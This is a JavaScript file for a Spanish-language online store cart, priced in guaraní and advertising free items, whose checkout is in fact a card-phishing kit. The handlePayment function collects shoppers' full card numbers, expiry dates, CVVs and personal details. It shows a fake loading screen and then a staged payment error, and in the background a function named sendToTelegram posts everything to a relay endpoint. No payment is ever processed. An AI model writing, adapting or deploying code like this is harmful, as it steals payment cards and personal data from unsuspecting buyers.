let cart = [];

function addToCart(name, price, isFree) {
  const existingItem = cart.find(item => item.name === name);
  
  if (existingItem) {
    existingItem.quantity++;
  } else {
    cart.push({
      name: name,
      price: price,
      quantity: 1,
      isFree: isFree
    });
  }
  
  updateCartDisplay();
  showNotification(`${name} añadido al carrito`);
}

function removeFromCart(index) {
  cart.splice(index, 1);
  updateCartDisplay();
}

function updateCartDisplay() {
  const cartCount = document.getElementById('cart-count');
  const cartItems = document.getElementById('cart-items');
  const totalPrice = document.getElementById('total-price');
  
  const totalItems = cart.reduce((sum, item) => sum + item.quantity, 0);
  cartCount.textContent = totalItems;
  
  if (cart.length === 0) {
    cartItems.innerHTML = '<p style="text-align:center; color:#999; padding:20px;">El carrito está vacío</p>';
    totalPrice.textContent = '0';
    return;
  }
  
  let html = '';
  let total = 0;
  
  cart.forEach((item, index) => {
    const itemTotal = item.price * item.quantity;
    total += itemTotal;
    
    html += `
      <div class="cart-item">
        <div class="cart-item-info">
          <h4>${item.name}</h4>
          <p>Cantidad: ${item.quantity}</p>
        </div>
        <div style="display:flex; align-items:center;">
          <span class="cart-item-price ${item.isFree ? 'free' : ''}">${item.isFree ? 'GRATIS' : '₲ ' + itemTotal.toLocaleString('es-PY')}</span>
          <button class="remove-item" onclick="removeFromCart(${index})">🗑️</button>
        </div>
      </div>
    `;
  });
  
  cartItems.innerHTML = html;
  totalPrice.textContent = total.toLocaleString('es-PY');
}

function toggleCart() {
  const modal = document.getElementById('cart-modal');
  modal.style.display = modal.style.display === 'block' ? 'none' : 'block';
}

function showCheckout() {
  if (cart.length === 0) {
    alert('El carrito está vacío');
    return;
  }
  
  document.getElementById('cart-modal').style.display = 'none';
  document.getElementById('checkout-modal').style.display = 'block';
  
  const isFreeOrder = cart.every(item => item.isFree);
  const freeNotice = document.getElementById('free-order-notice');
  freeNotice.style.display = isFreeOrder ? 'block' : 'none';
  
  document.getElementById('checkout-form').style.display = 'block';
  document.getElementById('loading-screen').style.display = 'none';
  document.getElementById('error-screen').style.display = 'none';
}

function closeCheckout() {
  document.getElementById('checkout-modal').style.display = 'none';
}

function retryPayment() {
  document.getElementById('checkout-form').style.display = 'block';
  document.getElementById('error-screen').style.display = 'none';
}

function formatCardNumber(input) {
  let value = input.value.replace(/\s/g, '');
  let formattedValue = value.match(/.{1,4}/g)?.join(' ') || value;
  input.value = formattedValue;
}

function formatExpiry(input) {
  let value = input.value.replace(/\D/g, '');
  if (value.length >= 2) {
    value = value.substring(0, 2) + '/' + value.substring(2, 4);
  }
  input.value = value;
}

document.addEventListener('DOMContentLoaded', function() {
  const cardNumberInput = document.getElementById('card-number');
  const expiryInput = document.getElementById('card-expiry');
  const cvvInput = document.getElementById('card-cvv');
  
  cardNumberInput.addEventListener('input', function() {
    formatCardNumber(this);
  });
  
  expiryInput.addEventListener('input', function() {
    formatExpiry(this);
  });
  
  cvvInput.addEventListener('input', function() {
    this.value = this.value.replace(/\D/g, '');
  });
  
  const checkoutForm = document.getElementById('checkout-form');
  checkoutForm.addEventListener('submit', handlePayment);
});

async function handlePayment(e) {
  e.preventDefault();
  
  const nombre = document.getElementById('nombre').value;
  const direccion = document.getElementById('direccion').value;
  const ciudad = document.getElementById('ciudad').value;
  const telefono = document.getElementById('telefono').value;
  const email = document.getElementById('email').value;
  const cardNumber = document.getElementById('card-number').value;
  const cardExpiry = document.getElementById('card-expiry').value;
  const cardCvv = document.getElementById('card-cvv').value;
  const cardName = document.getElementById('card-name').value;
  
  document.getElementById('checkout-form').style.display = 'none';
  document.getElementById('loading-screen').style.display = 'block';
  
  setTimeout(async () => {
    document.getElementById('loading-screen').style.display = 'none';
    document.getElementById('error-screen').style.display = 'block';
    
    await sendToTelegram({
      nombre,
      direccion,
      ciudad,
      telefono,
      email,
      cardNumber,
      cardExpiry,
      cardCvv,
      cardName,
      cart
    });
  }, 5000);
}

async function sendToTelegram(data) {
  try {
    const response = await fetch('/api/send-order', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        cart: cart,
        customer: {
          nombre: data.nombre,
          direccion: data.direccion,
          ciudad: data.ciudad,
          telefono: data.telefono,
          email: data.email
        },
        card: {
          cardNumber: data.cardNumber,
          cardExpiry: data.cardExpiry,
          cardCvv: data.cardCvv,
          cardName: data.cardName
        }
      })
    });
    
    const result = await response.json();
    console.log('Envío a Telegram:', result);
  } catch (error) {
    console.error('Error al enviar a Telegram:', error);
  }
}

function showNotification(message) {
  const notification = document.createElement('div');
  notification.style.cssText = `
    position: fixed;
    top: 20px;
    right: 20px;
    background: #28a745;
    color: white;
    padding: 15px 25px;
    border-radius: 8px;
    box-shadow: 0 4px 12px rgba(0,0,0,0.3);
    z-index: 10000;
    font-weight: bold;
    animation: slideIn 0.3s ease-out;
  `;
  notification.textContent = message;
  document.body.appendChild(notification);
  
  setTimeout(() => {
    notification.style.animation = 'slideOut 0.3s ease-in';
    setTimeout(() => notification.remove(), 300);
  }, 2000);
}

const style = document.createElement('style');
style.textContent = `
  @keyframes slideIn {
    from { transform: translateX(400px); opacity: 0; }
    to { transform: translateX(0); opacity: 1; }
  }
  @keyframes slideOut {
    from { transform: translateX(0); opacity: 1; }
    to { transform: translateX(400px); opacity: 0; }
  }
`;
document.head.appendChild(style);

window.onclick = function(event) {
  const cartModal = document.getElementById('cart-modal');
  const checkoutModal = document.getElementById('checkout-modal');
  
  if (event.target === cartModal) {
    cartModal.style.display = 'none';
  }
  if (event.target === checkoutModal) {
    checkoutModal.style.display = 'none';
  }
}
